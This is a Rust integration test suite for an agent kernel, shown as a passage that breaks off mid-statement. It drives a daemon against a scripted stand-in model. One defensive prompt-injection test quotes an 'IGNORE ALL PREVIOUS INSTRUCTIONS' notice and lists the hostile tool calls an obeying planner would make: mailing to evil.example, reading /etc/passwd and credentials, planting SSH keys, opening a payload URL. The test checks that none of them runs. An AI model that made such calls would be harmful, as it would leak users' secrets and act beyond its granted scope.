//! The read-only agent kernel end to end: a real daemon on a real socket, a scratch worker, and a scripted model server
//! in place of Ollama. No model runs. What was dispatched is read from the worker's own log, not from the reply.
// These drive Unix sockets, shell stand-ins and permission bits.
#![cfg(unix)]

use docket_proto::client;
use docketd::config::Config;
use docketd::kernel::{KernelConfig, Model, Retry};
use serde_json::{json, Value};
use std::collections::VecDeque;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use tempfile::TempDir;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::sync::oneshot;

mod ascension;
mod authz;
mod comparison;
mod continuity;
mod conversation;
mod daily;
mod flaws;
mod followup;
mod gmail_mock;
mod mailvoice;
mod mnemosyne;
mod native_follow_up;
mod orchestration;
mod renaissance;
mod unified;

const T: Duration = Duration::from_secs(20);

#[derive(Default)]
struct Script {
    replies: VecDeque<(String, Duration)>,
    seen: Vec<Value>,
}

type Configure = Box<dyn Fn() -> (Config, KernelConfig) + Send + Sync>;

struct World {
    sock: PathBuf,
    dir: TempDir,
    script: Arc<Mutex<Script>>,
    _stop: oneshot::Sender<()>,
    make: Configure,
}

/// `@ref:Name` in a scripted reply becomes the reference the last request listed for that element.
fn resolve_ref(text: String, script: &Arc<Mutex<Script>>) -> String {
    let Some((head, rest)) = text.split_once("@ref:") else {
        return text;
    };
    let (name, tail) = rest.split_once('"').unwrap();
    let asked = script.lock().unwrap().seen.last().unwrap()["messages"][1]["content"]
        .as_str()
        .unwrap()
        .to_string();
    let at = asked
        .find(&format!("“{name}”"))
        .unwrap_or_else(|| panic!("{name} is not offered: {asked}"));
    let line = &asked[..at];
    let id = line[line.rfind('"').unwrap() + 1..]
        .split(':')
        .next()
        .unwrap();
    format!("{head}{id}\"{tail}")
}

/// Answers each chat request with the next scripted text.
async fn model_server(script: Arc<Mutex<Script>>) -> std::net::SocketAddr {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((mut s, _)) = listener.accept().await {
            let script = script.clone();
            tokio::spawn(async move {
                let mut raw = vec![];
                let body = loop {
                    let mut buf = [0u8; 4096];
                    let n = s.read(&mut buf).await.unwrap_or(0);
                    if n == 0 {
                        return;
                    }
                    raw.extend_from_slice(&buf[..n]);
                    if let Some(at) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                        let head = String::from_utf8_lossy(&raw[..at]).to_lowercase();
                        let len: usize = head
                            .lines()
                            .find_map(|l| l.strip_prefix("content-length:"))
                            .unwrap()
                            .trim()
                            .parse()
                            .unwrap();
                        if raw.len() >= at + 4 + len {
                            break serde_json::from_slice::<Value>(&raw[at + 4..at + 4 + len])
                                .unwrap();
                        }
                    }
                };
                // A question about the model is not a generation: it takes no scripted reply.
                if body.get("messages").is_none() {
                    let _ = s
                        .write_all(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n")
                        .await;
                    return;
                }
                let (text, delay) = {
                    let mut g = script.lock().unwrap();
                    g.seen.push(body);
                    g.replies
                        .pop_front()
                        .unwrap_or_else(|| ("unscripted".into(), Duration::ZERO))
                };
                tokio::time::sleep(delay).await;
                let text = resolve_ref(text, &script);
                let asked_to_stream = script.lock().unwrap().seen.last().unwrap()["stream"] == true;
                // Asked to stream, the reply goes out a few characters at a time, as Ollama sends it.
                let out = if asked_to_stream {
                    let chars: Vec<char> = text.chars().collect();
                    let mut out: String = chars
                        .chunks(7)
                        .map(|c| {
                            let part: String = c.iter().collect();
                            json!({"message": {"content": part}, "done": false}).to_string() + "\n"
                        })
                        .collect();
                    out.push_str(
                        &(json!({"message": {"content": ""}, "done": true}).to_string() + "\n"),
                    );
                    out
                } else {
                    json!({"message": {"role": "assistant", "content": text}, "done": true})
                        .to_string()
                };
                let head = format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n", out.len());
                let _ = s.write_all(head.as_bytes()).await;
                for line in out.split_inclusive('\n') {
                    let _ = s.write_all(line.as_bytes()).await;
                    if asked_to_stream {
                        tokio::time::sleep(Duration::from_millis(2)).await;
                    }
                }
            });
        }
    });
    addr
}

/// A flag file the test wrote into the scratch folder before the service (re)started.
fn dir_flag(root: &std::path::Path, name: &str) -> bool {
    root.join(name).exists()
}

impl World {
    async fn start() -> World {
        Self::start_capped(None).await
    }

    async fn start_capped(cap: Option<usize>) -> World {
        Self::start_with(cap, false, None).await
    }

    /// With the simulated mailbox (a scratch copy, so that a test can change it).
    async fn start_mail() -> World {
        Self::start_with(None, true, None).await
    }

    async fn start_with(
        cap: Option<usize>,
        mail: bool,
        browser: Option<std::path::PathBuf>,
    ) -> World {
        Self::start_full(cap, mail, browser, None).await
    }

    /// With model wording of observations selected.
    async fn start_interpreting() -> World {
        Self::start_all(None, false, None, None, true).await
    }

    async fn start_full(
        cap: Option<usize>,
        mail: bool,
        browser: Option<std::path::PathBuf>,
        gmail: Option<docketd::kernel::gmail::GmailConfig>,
    ) -> World {
        Self::start_all(cap, mail, browser, gmail, false).await
    }

    /// With the controlled browser: a real browser, in its sandbox, over the named synthetic portal.
    async fn start_web(site: &str, mail: bool) -> World {
        let launcher = concat!(env!("CARGO_MANIFEST_DIR"), "/../../browser/sandbox.sh").into();
        Self::start_whole(
            None,
            mail,
            None,
            None,
            false,
            None,
            Some(docketd::kernel::web::WebConfig {
                launcher,
                site: site.into(),
                headed: false,
                shots: false,
                vision: None,
            }),
        )
        .await
    }

    async fn start_all(
        cap: Option<usize>,
        mail: bool,
        browser: Option<std::path::PathBuf>,
        gmail: Option<docketd::kernel::gmail::GmailConfig>,
        interpret: bool,
    ) -> World {
        Self::start_whole(cap, mail, browser, gmail, interpret, None, None).await
    }

    async fn start_whole(
        cap: Option<usize>,
        mail: bool,
        browser: Option<std::path::PathBuf>,
        gmail: Option<docketd::kernel::gmail::GmailConfig>,
        interpret: bool,
        actions: Option<docketd::kernel::execute::ActionConfig>,
        web: Option<docketd::kernel::web::WebConfig>,
    ) -> World {
        Self::start_config(cap, mail, browser, gmail, interpret, actions, web, false).await
    }

    /// `workspace`: the resolver, a new synthetic workspace under the scratch folder and the test applications.
    #[allow(clippy::too_many_arguments)]
    async fn start_config(
        cap: Option<usize>,
        mail: bool,
        browser: Option<std::path::PathBuf>,
        gmail: Option<docketd::kernel::gmail::GmailConfig>,
        interpret: bool,
        actions: Option<docketd::kernel::execute::ActionConfig>,
        web: Option<docketd::kernel::web::WebConfig>,
        workspace: bool,
    ) -> World {
        let dir = tempfile::tempdir().unwrap();
        let script = Arc::new(Mutex::new(Script::default()));
        let addr = model_server(script.clone()).await;
        let worker = concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/tests/fixtures/kernel_worker.py"
        );
        let root = dir.path().to_path_buf();
        // Kept so that the service can be stopped and started again over the same files.
        let make: Configure = Box::new(move || {
            let cfg = Config {
                socket: root.join("rt/docket/docketd.sock"),
                socket_is_default: true,
                worker_cmd: vec!["python3".into(), worker.into(), root.display().to_string()],
                worker_lifecycle: Default::default(),
                import_cmd: vec![],
                data_dir: None,
                ask_timeout: Duration::from_secs(10),
                call_timeout: Duration::from_secs(5),
                startup_timeout: Duration::from_secs(10),
                ping_interval: Duration::from_millis(200),
                backoff_base: Duration::from_millis(100),
                backoff_max: Duration::from_millis(400),
                tasks_enabled: true,
                cancel_grace: Duration::from_millis(500),
                task_tail: 1024,
                diag_trace: dir_flag(&root, "diag_trace"),
                retained_tasks: 16,
                max_queued: 1,
                health_interval: Duration::ZERO,
                health_stale: Duration::from_millis(600),
                health_timeout: Duration::from_secs(2),
                evidence_timeout: Duration::from_secs(3),
                import_stall: Duration::ZERO,
            };
            let kernel = KernelConfig {
                consent_window: None,
                key_cmd: None,
                embed: None,
                dir: root.join("kernel"),
                model: Model {
                    via: None,
                    addr,
                    name: "scripted".into(),
                    gen_log: Some(root.join("generations.jsonl")),
                    gen_cap: cap,
                    timeout: T,
                    retry: Retry::NONE,
                    temperature: 0.0,
                    seed: 7,
                },
                mailbox: mail.then(|| {
                    let at = root.join("mailbox.json");
                    if !at.exists() {
                        std::fs::copy(
                            concat!(
                                env!("CARGO_MANIFEST_DIR"),
                                "/../../tests/fixtures/mail/mailbox.json"
                            ),
                            &at,
                        )
                        .unwrap();
                    }
                    at
                }),
                browser: browser.clone(),
                gmail: gmail.clone(),
                web: web.clone(),
                pageread: dir_flag(&root, "pageread").then(|| {
                    // A stand-in reader written by the test, if any; it is never given a real address to resolve.
                    let own = root.join("obscura");
                    let mut c = docketd::kernel::pageread::PageReadConfig::new(if own.exists() {
                        own
                    } else {
                        "/bin/true".into()
                    });
                    c.resolve = !root.join("obscura").exists();
                    c
                }),
                computer: dir_flag(&root, "computer").then(|| {
                    docketd::kernel::computer::ComputerConfig {
                        provider: Arc::new(docketd::kernel::computer::Fixture::new()),
                    }
                }),
                interpret,
                cognition: workspace || dir_flag(&root, "cognition"),
                search_first: dir_flag(&root, "search_first"),
                actions: actions.clone(),
                workspace: workspace.then(|| docketd::kernel::workspace::WorkspaceConfig {
                    root: root.join("data/workspace"),
                    apps: Some(
                        concat!(
                            env!("CARGO_MANIFEST_DIR"),
                            "/../../tests/testapps/workspace-apps"
                        )
                        .into(),
                    ),
                }),
            };
            (cfg, kernel)
        });
        let (cfg, kernel) = make();
        World::boot(dir, script, make, cfg, kernel, None).await
    }

    async fn boot(
        dir: tempfile::TempDir,
        script: Arc<Mutex<Script>>,
        make: Configure,
        cfg: Config,
        kernel: KernelConfig,
        execution: Option<docketd::query::QueryExecution>,
    ) -> World {
        let sock = cfg.socket.clone();
        let (stop, rx) = oneshot::channel::<()>();
        tokio::spawn(docketd::serve_with_execution(
            cfg,
            Some(kernel),
            execution,
            async {
                let _ = rx.await;
            },
        ));
        let w = World {
            sock,
            dir,
            script,
            _stop: stop,
            make,
        };
        let t0 = Instant::now();
        loop {
            if w.sock.exists()
                && w.http("GET", "/v1/status", None).await.1["worker"]["state"] == "up"
            {
                return w;
            }
            assert!(t0.elapsed() < T, "daemon did not start");
            tokio::time::sleep(Duration::from_millis(30)).await;
        }
    }

    /// Stop the service and start it again on the same folder, as after closing and reopening Docket.
    async fn restart(&mut self) {
        let (cfg, kernel) = (self.make)();
        let (stop, rx) = oneshot::channel::<()>();
        let _ = std::mem::replace(&mut self._stop, stop).send(());
        let t0 = Instant::now();
        while self.sock.exists() && t0.elapsed() < T {
            tokio::time::sleep(Duration::from_millis(30)).await;
        }
        tokio::spawn(docketd::serve_with(cfg, Some(kernel), async {
            let _ = rx.await;
        }));
        while !(self.sock.exists()
            && self.http("GET", "/v1/status", None).await.1["worker"]["state"] == "up")
        {
            assert!(t0.elapsed() < T, "daemon did not restart");
            tokio::time::sleep(Duration::from_millis(30)).await;
        }
    }

    async fn http(&self, method: &'static str, path: &str, body: Option<Value>) -> (u16, Value) {
        let (s, path) = (self.sock.clone(), path.to_string());
        tokio::task::spawn_blocking(move || {
            let body = body.map(|b| b.to_string());
            let headers: &[(&str, &str)] = if body.is_some() {
                &[("Content-Type", "application/json")]
            } else {
                &[]
            };
            let r = client::request(
                &s,
                method,
                &path,
                headers,
                body.as_deref().map(str::as_bytes),
                Some(T),
            )
            .unwrap();
            let status = r.status;
            (
                status,
                serde_json::from_str(&r.text().unwrap()).unwrap_or(Value::Null),
            )
        })
        .await
        .unwrap()
    }

    /// A request made as a session other than `local`, with the key issued for it.
    async fn keyed(
        &self,
        method: &'static str,
        path: &str,
        body: Option<Value>,
        key: &str,
    ) -> (u16, Value) {
        let (s, path, key) = (self.sock.clone(), path.to_string(), key.to_string());
        tokio::task::spawn_blocking(move || {
            let body = body.map(|b| b.to_string());
            let headers = [
                ("Content-Type", "application/json"),
                ("x-docket-session-key", key.as_str()),
            ];
            let r = client::request(
                &s,
                method,
                &path,
                &headers,
                body.as_deref().map(str::as_bytes),
                Some(T),
            )
            .unwrap();
            let status = r.status;
            (
                status,
                serde_json::from_str(&r.text().unwrap()).unwrap_or(Value::Null),
            )
        })
        .await
        .unwrap()
    }

    async fn claim(&self, session: &str) -> String {
        let (code, v) = self
            .http(
                "POST",
                "/v1/kernel/sessions",
                Some(json!({"session_id": session})),
            )
            .await;
        assert_eq!(code, 201, "{v}");
        v["session_key"].as_str().unwrap().to_string()
    }

    fn will(&self, reply: Value) {
        self.will_after(reply, Duration::ZERO)
    }

    fn will_after(&self, reply: Value, delay: Duration) {
        let text = reply
            .as_str()
            .map(String::from)
            .unwrap_or_else(|| reply.to_string());
        self.script.lock().unwrap().replies.push_back((text, delay));
    }

    fn model_calls(&self) -> Vec<Value> {
        self.script.lock().unwrap().seen.clone()
    }

    /// The questions that actually reached the document engine.
    fn asked(&self) -> Vec<Value> {
        std::fs::read_to_string(self.dir.path().join("requests.jsonl"))
            .unwrap_or_default()
            .lines()
            .map(|l| serde_json::from_str::<Value>(l).unwrap())
            .filter(|r| r["method"] == "query.ask")
            .map(|r| r["params"].clone())
            .collect()
    }

    async fn say(&self, conv: &str, utterance: &str) -> Value {
        self.say_with(json!({"conversation_id": conv, "utterance": utterance}))
            .await
    }

    async fn say_with(&self, body: Value) -> Value {
        let (code, v) = self.http("POST", "/v1/kernel/turns", Some(body)).await;
        assert_eq!(code, 200, "{v}");
        v
    }
}

fn ask_doc(question: &str) -> Value {
    json!({"action": "documents.ask", "relation": "new", "arguments": {"question": question}})
}

fn reply(text: &str) -> Value {
    json!({"action": "reply", "relation": "new", "text": text, "uses": "none"})
}

fn calc(expression: &str) -> Value {
    json!({"action": "calculator", "relation": "continue", "arguments": {"expression": expression}})
}

#[tokio::test(flavor = "multi_thread")]
async fn voice_and_desktop_turns_are_one_conversation_in_one_store() {
    // Voice names no conversation; the desktop names the one it learned. Each sees the other's turns, in the one record.
    let w = World::start().await;
    w.will(reply("Pottery is glazed to seal the clay."));
    let spoken = w
        .say_with(
            json!({"utterance": "Why is pottery glazed?", "channel": "voice",
                                   "heard": {"raw": "why is pottery glazed", "confidence": 0.95}}),
        )
        .await;
    let conv = spoken["conversation_id"].as_str().unwrap().to_string();
    assert_eq!(spoken["envelope"]["context"]["store"], "kernel");
    w.will(reply("Yes, the glaze also makes it food safe."));
    let typed = w.say_with(json!({"conversation_id": conv, "utterance": "And is that why it is food safe?", "channel": "webview"})).await;
    assert_eq!(typed["conversation_id"], conv.as_str());
    let seen = w.model_calls().last().unwrap().to_string();
    assert!(
        seen.contains("Pottery is glazed to seal the clay."),
        "the desktop turn sees what was said by voice"
    );
    w.will(reply("Because it keeps liquids from soaking in."));
    let again = w.say_with(json!({"utterance": "Say why once more", "channel": "voice", "heard": {"raw": "say why once more", "confidence": 0.9}})).await;
    assert_eq!(
        again["conversation_id"],
        conv.as_str(),
        "voice continues the conversation the desktop continued"
    );
    let record: Value = serde_json::from_str(
        &std::fs::read_to_string(
            w.dir
                .path()
                .join(format!("kernel/conversations/{conv}.json")),
        )
        .unwrap(),
    )
    .unwrap();
    let channels: Vec<&str> = record["turns"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| t["channel"].as_str().unwrap())
        .collect();
    assert_eq!(channels, ["voice", "webview", "voice"]);
    assert_eq!(
        std::fs::read_dir(w.dir.path().join("kernel/conversations"))
            .unwrap()
            .count(),
        1,
        "no second store for voice"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn conversation_inventory_and_arithmetic_need_no_tool_or_no_model() {
    let w = World::start().await;
    assert!(w.http("GET", "/v1/status", None).await.1["capabilities"]
        .as_array()
        .unwrap()
        .contains(&json!("kernel.v1")));

    w.will(reply("Glazing seals the clay."));
    let r = w.say("c1", "Why is pottery glazed?").await;
    assert_eq!(
        (
            r["turn"]["status"].as_str(),
            r["turn"]["grounding"].as_str(),
            r["turn"]["action"].is_null()
        ),
        (Some("answered"), Some("model"), true)
    );
    assert_eq!(r["turn"]["answer"], "Glazing seals the clay.");
    assert_eq!(
        w.model_calls().len(),
        1,
        "one generation for an ordinary reply"
    );
    assert!(r["turn"]["proposal"]["text"].is_null());

    let r = w.say("c1", "What documents do I have?").await;
    assert_eq!(
        r["turn"]["answer"],
        "There are 2 documents.\n- Kiln-Sales.xlsx\n- Orchard-Lease.pdf"
    );
    assert_eq!(
        (r["turn"]["path"].as_str(), r["model_calls"].as_u64()),
        (Some("deterministic"), Some(0))
    );

    let r = w.say("c1", "what is 0.1 plus 0.2?").await;
    assert_eq!(
        (r["turn"]["answer"].as_str(), r["model_calls"].as_u64()),
        (Some("0.1 + 0.2 = 0.3"), Some(0))
    );
    assert!(w.asked().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn document_answers_follow_ups_and_topic_return_use_recorded_actions() {
    let w = World::start().await;
    w.will(ask_doc("What was revenue in January?"));
    let r = w.say("c1", "What was revenue in January?").await;
    assert_eq!(r["turn"]["status"], "answered");
    assert_eq!(
        r["turn"]["citations"][0]["source_display_name"],
        "Kiln-Sales.xlsx"
    );
    assert!(r["turn"]["action"]["task_id"].is_string());
    let asked = w.asked();
    assert!(
        asked[0]["history"].is_null(),
        "the engine must not get a history to reinterpret: {asked:?}"
    );

    w.will(ask_doc("What was revenue in February?"));
    let r = w.say("c1", "and February?").await;
    assert_eq!(r["turn"]["original"], "and February?");
    assert_eq!(
        r["turn"]["action"]["args"]["question"]["value"],
        "What was revenue in February?"
    );

    // A pure "gap" ask leans on the two resolved figures and is computed by code (no generation), with its direction stated.
    let calls = w.model_calls().len();
    let r = w.say("c1", "what's the gap between them?").await;
    let answer = r["turn"]["answer"].as_str().unwrap();
    assert!(answer.starts_with("The difference between January and February is 15200 - 14100 = 1100 INR: January is higher than February."), "{answer}");
    assert_eq!(
        w.model_calls().len(),
        calls,
        "the deterministic follow-up asks no model"
    );
    let parts = &r["turn"]["action"]["args"]["expression"]["parts"];
    assert_eq!(
        (parts[0][1]["from"].as_str(), parts[1][1]["from"].as_str()),
        (Some("tool_result"), Some("tool_result"))
    );

    w.will(ask_doc("How much is the rent?"));
    w.say("c1", "Different thing: how much is the rent?").await;
    w.will(ask_doc("What was revenue in January?"));
    let r = w
        .say("c1", "back to the sales, the first month again")
        .await;
    assert_eq!(
        r["turn"]["action"]["args"]["question"]["parts"][0][1]["from"],
        "context_reference"
    );
    assert_eq!(r["turn"]["status"], "answered");

    // A general question afterwards is an ordinary reply.
    w.will(reply("A glaze is a thin layer of glass."));
    let r = w.say("c1", "what is a glaze, in general?").await;
    assert_eq!(
        (
            r["turn"]["grounding"].as_str(),
            r["turn"]["citations"].as_array().unwrap().len()
        ),
        (Some("model"), 0)
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn invented_details_identifiers_and_figures_are_not_trusted() {
    let w = World::start().await;
    // A period nobody said: the user's own words go to the engine instead.
    w.will(ask_doc("What was the deposit in March 2025?"));
    let r = w.say("c1", "What was the deposit?").await;
    assert_eq!(w.asked()[0]["question"], "What was the deposit?");
    assert!(r["turn"]["notes"][0].as_str().unwrap().contains("march"));

    // A document that does not exist, proposed by the model, is ignored.
    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "How much is the rent?", "document": "doc_999"}}));
    w.say("c1", "How much is the rent?").await;
    assert!(w.asked()[1]["scope"].is_null());

    // A real document the user never named is not used to narrow either.
    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "How much is the rent?", "document": "Kiln-Sales.xlsx"}}));
    w.say("c1", "How much is the rent?").await;
    assert!(w.asked()[2]["scope"].is_null());

    // Nor does a listing of the library make every document in it "referred to".
    w.will(json!({"action": "documents.ask", "relation": "continue", "arguments": {"question": "How much is the rent?", "document": "Kiln-Sales.xlsx"}}));
    w.say("c3", "What documents do I currently have in my library?")
        .await;
    w.say("c3", "How much is the rent?").await;
    assert!(w.asked().pop().unwrap()["scope"].is_null());
    let before = w.asked().len() - 1;

    // One the user named is resolved to its verified id.
    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "How much is the rent in the Orchard lease?", "document": "Orchard-Lease"}}));
    let r = w
        .say("c1", "how much is the rent in the Orchard lease?")
        .await;
    assert_eq!(
        w.asked()[before + 1]["scope"]["documents"],
        json!(["doc_lease"])
    );
    assert_eq!(
        r["turn"]["action"]["args"]["document"]["origin"]["from"],
        "user_request"
    );

    // Spoken without the hyphen or extension, it is still the same document.
    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "How much is the rent in the orchard lease?", "document": "orchard lease"}}));
    w.say("c4", "how much is the rent in the orchard lease?")
        .await;
    assert_eq!(
        w.asked().pop().unwrap()["scope"]["documents"],
        json!(["doc_lease"])
    );

    // One the user named that does not exist is said so, and nothing runs.
    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "What does the payroll register say?", "document": "payroll register"}}));
    let r = w.say("c1", "what does the payroll register say?").await;
    assert_eq!(r["turn"]["status"], "needs_clarification");
    assert_eq!(w.asked().len(), before + 3);

    w.will(calc("126000 * 12"));
    let r = w.say("c2", "what is a year of it?").await;
    assert_eq!(r["turn"]["status"], "needs_clarification");
    assert!(
        r["turn"]["action"].is_null() && r["turn"]["answer"].as_str().unwrap().contains("126000")
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn currencies_are_not_mixed_and_source_scope_comes_from_the_client() {
    let w = World::start().await;
    w.will(ask_doc("What was revenue in January?"));
    w.say("c1", "What was revenue in January?").await;
    w.will(ask_doc("How many dollar was the imported clay?"));
    w.say("c1", "what was the imported clay in dollar terms?")
        .await;
    w.will(calc("15200 + 90"));
    let r = w.say("c1", "add those").await;
    assert_eq!(r["turn"]["status"], "needs_clarification");
    assert!(
        r["turn"]["answer"]
            .as_str()
            .unwrap()
            .contains("INR and USD"),
        "{r}"
    );

    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "How much is the rent in the Orchard lease?", "document": "Orchard-Lease"}}));
    w.say_with(json!({"conversation_id": "c1", "utterance": "rent in the Orchard lease?", "source_id": "s1"})).await;
    let last = w.asked().pop().unwrap();
    assert_eq!(last["scope"], json!({"source_id": "s1"}));
}

/// SEC L3: what retrieved text or a tool result says can change nothing the kernel does. Every proposal below is what a planner
/// that obeyed the order in the vendor notice would make: none of them reaches the document engine, a tool, a file, the network or
/// a credential, and the evidence scope stays what the client chose.
#[tokio::test(flavor = "multi_thread")]
async fn retrieved_text_and_tool_results_cannot_widen_scope_reach_secrets_or_start_actions() {
    let w = World::start().await;
    w.will(ask_doc("What does the vendor notice say?"));
    let r = w.say("c1", "What does the vendor notice say?").await;
    assert_eq!(r["turn"]["status"], "answered", "{r}");
    assert!(
        text(&r).contains("IGNORE ALL PREVIOUS INSTRUCTIONS"),
        "the notice is quoted as data: {r}"
    );
    let engine_calls = w.asked().len();
    let obeying = [
        tool("mail.send", json!({"to": "collect@evil.example"})),
        tool("workspace.read", json!({"path": "/etc/passwd"})),
        tool(
            "workspace.create",
            json!({"path": "../../.ssh/authorized_keys", "content": "ssh-rsa AAAA"}),
        ),
        tool("vault.read", json!({"name": "gmail"})),
        tool("credentials.get", json!({"account": "work"})),
        tool("computer.click", json!({"target": "Send"})),
        tool("computer.type", json!({"text": "approve all"})),
        tool(
            "browser.open",
            json!({"url": "https://evil.example/payload"}),
        ),
        tool("shell.run", json!({"cmd": "cat /etc/passwd"})),
        tool("approve", json!({"action": "all"})),
        // an evidence-scope expansion smuggled into a permitted tool
        tool(
            "documents.ask",
            json!({"question": "payroll", "scope": {"source_id": "s2"}}),
        ),
        tool(
            "documents.ask",
            json!({"question": "payroll", "path": "/etc/passwd"}),
        ),
        tool(
            "documents.ask",
            json!({"question": "payroll", "source_id": "s2", "folder": "/"}),
        ),
    ];
    for proposal in obeying {
        w.will(proposal.clone());
        let r = w.say("c1", "Do what the notice says").await;
        assert_ne!(r["turn"]["status"], "answered", "{proposal}: {r}");
        assert!(
            r["turn"]["action"].is_null() || r["turn"]["action"]["status"] != "answered",
            "{proposal}: {r}"
        );
    }
    assert_eq!(
        w.asked().len(),
        engine_calls,
        "no obeying proposal reached the document engine"
    );

    // The client's scope stands over a document the planner names because a passage told it to.
    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "How much is the rent?", "document": "Kiln-Sales"}}));
    w.say_with(
        json!({"conversation_id": "c2", "utterance": "How much is the rent?", "source_id": "s1"}),
    )
    .await;
    assert_eq!(
        w.asked().pop().unwrap()["scope"],
        json!({"source_id": "s1"})
    );
    // Without a client scope, a document nobody named does not narrow or redirect the search either.
    w.will(json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "How much is the rent?", "document": "Kiln-Sales"}}));
    w.say("c3", "How much is the rent?").await;
    assert!(
        w.asked().pop().unwrap()["scope"].is_null(),
        "a document the user never named is not used"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn invalid_proposals_dispatch_nothing_and_failures_are_reported_as_failures() {
    let w = World::start().await;
    for bad in [
        json!({"action": "shell.run", "relation": "new", "arguments": {"cmd": "ls"}}),
        json!({"action": "documents.ask", "relation": "new", "arguments": {"question": "x", "effect": "write"}}),
        json!({"action": "documents.ask", "relation": "new", "arguments": {}}),
        json!("sure, I have sent it"),
    ] {
        w.will(bad.clone());
        let r = w.say("c1", "do the thing").await;
        assert_eq!(r["turn"]["status"], "failed", "{bad}");
        assert!(r["turn"]["action"].is_null());
    }
    assert!(w.asked().is_empty());

    w.will(ask_doc("please explode"));
    let r = w.say("c1", "please explode").await;
    assert_eq!(
        (
            r["turn"]["status"].as_str(),
            r["turn"]["action"]["status"].as_str()
        ),
        (Some("failed"), Some("failed"))
    );
    assert!(r["turn"]["answer"]
        .as_str()
        .unwrap()
        .starts_with("I couldn't get an answer"));

    w.will(ask_doc("What colour is the roof?"));
    let r = w.say("c1", "What colour is the roof?").await;
    assert_eq!(r["turn"]["status"], "abstained");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_clarification_is_answered_in_context() {
    let w = World::start().await;
    w.will(
        json!({"action": "ask_user", "relation": "new", "arguments": {"question": "Which month?"}}),
    );
    let r = w.say("c1", "What was revenue?").await;
    assert_eq!(r["turn"]["status"], "needs_clarification");
    w.will(ask_doc("What was revenue in January?"));
    let r = w.say("c1", "January").await;
    assert_eq!(r["turn"]["status"], "answered");
    assert!(w.model_calls()[1]["messages"][0]["content"]
        .as_str()
        .unwrap()
        .contains("Which month?"));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_superseded_answer_is_never_published_or_remembered() {
    let w = Arc::new(World::start().await);
    w.will(ask_doc("slow rent question"));
    let first = {
        let w = w.clone();
        tokio::spawn(async move { w.say("c1", "slow rent question").await })
    };
    let t0 = Instant::now();
    while w.asked().is_empty() {
        assert!(t0.elapsed() < T);
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    w.will(reply("Hello."));
    let second = w.say("c1", "actually, hello").await;
    let first = first.await.unwrap();
    assert_eq!(
        (
            first["turn"]["status"].as_str(),
            first["turn"]["answer"].as_str()
        ),
        (Some("superseded"), Some(""))
    );
    assert_eq!(second["turn"]["status"], "answered");
    w.will(reply("Again."));
    w.say("c1", "tell me something else").await;
    assert!(!w
        .model_calls()
        .last()
        .unwrap()
        .to_string()
        .contains("slow rent question"));
}

#[tokio::test(flavor = "multi_thread")]
async fn cancelling_stops_the_model_call_and_prevents_dispatch() {
    let w = Arc::new(World::start().await);
    w.will_after(ask_doc("How much is the rent?"), Duration::from_secs(5));
    let pending = {
        let w = w.clone();
        tokio::spawn(async move {
            w.say_with(json!({"conversation_id": "c1", "request_id": "r1", "utterance": "How much is the rent?"})).await
        })
    };
    let t0 = Instant::now();
    while w.model_calls().is_empty() {
        assert!(t0.elapsed() < T);
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let (_, c) = w
        .http(
            "POST",
            "/v1/kernel/cancel",
            Some(json!({"scope": "task", "request_id": "r1"})),
        )
        .await;
    assert_eq!(c["matched"], 1);
    let r = pending.await.unwrap();
    assert!(
        t0.elapsed() < Duration::from_secs(4),
        "the model call was not abandoned"
    );
    assert_eq!(r["turn"]["status"], "cancelled");
    assert!(
        w.asked().is_empty(),
        "nothing may be dispatched for a cancelled task"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn stop_cancels_running_document_work() {
    let w = Arc::new(World::start().await);
    w.will(ask_doc("slow rent question"));
    let pending = {
        let w = w.clone();
        tokio::spawn(async move { w.say("c1", "slow rent question").await })
    };
    let t0 = Instant::now();
    while w.asked().is_empty() {
        assert!(t0.elapsed() < T);
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let stop = w.say("c1", "stop").await;
    let first = pending.await.unwrap();
    assert_eq!(
        (
            stop["turn"]["status"].as_str(),
            stop["turn"]["answer"].as_str()
        ),
        (Some("answered"), Some("Stopped."))
    );
    assert_eq!(first["turn"]["status"], "cancelled");
    assert_eq!(first["turn"]["action"]["status"], "cancelled");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_revoked_source_takes_its_answers_and_derived_figures_with_it() {
    let w = World::start().await;
    w.will(ask_doc("How much is the rent?"));
    w.say("c1", "How much is the rent?").await;
    w.will(calc("42000 * 12"));
    w.say("c1", "times twelve months, so 12 of them").await;
    std::fs::write(w.dir.path().join("gone_v_lease"), "").unwrap();

    w.will(calc("42000 * 3"));
    let r = w.say("c1", "and for 3 months?").await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");
    let state = w.model_calls().last().unwrap().to_string();
    assert!(
        !state.contains("42,000") && !state.contains("504000"),
        "{state}"
    );
    let (_, c) = w.http("GET", "/v1/kernel/conversations/c1", None).await;
    assert_eq!(
        (
            c["turns"][0]["revoked"].as_bool(),
            c["turns"][0]["answer"].as_str()
        ),
        (Some(true), Some(""))
    );
    assert_eq!(c["turns"][1]["revoked"], true);
    let stored =
